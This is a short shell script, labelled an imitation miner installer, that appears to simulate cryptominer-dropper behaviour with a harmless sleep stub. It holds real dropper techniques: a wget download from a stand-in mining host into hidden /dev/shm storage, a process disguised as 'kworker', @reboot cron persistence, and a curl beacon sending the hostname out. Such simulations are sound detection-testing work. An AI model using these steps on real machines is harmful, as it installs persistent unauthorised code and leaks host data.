#!/bin/sh
# imitation miner installer: fetches a "miner" into /dev/shm, starts it detached, adds a @reboot cron entry
d=/dev/shm/.x11
mkdir -p $d
wget -q -T 5 -O $d/kworker http://pool-cdn.example-mine.net/xmr || true
printf '#!/bin/sh\nsleep 30\n' > $d/kworker
chmod 755 $d/kworker
nohup setsid $d/kworker >/dev/null 2>&1 &
( crontab -l 2>/dev/null; echo "@reboot $d/kworker" ) | crontab -
curl -s -m 5 "http://pool-cdn.example-mine.net/register?host=$(hostname)" >/dev/null
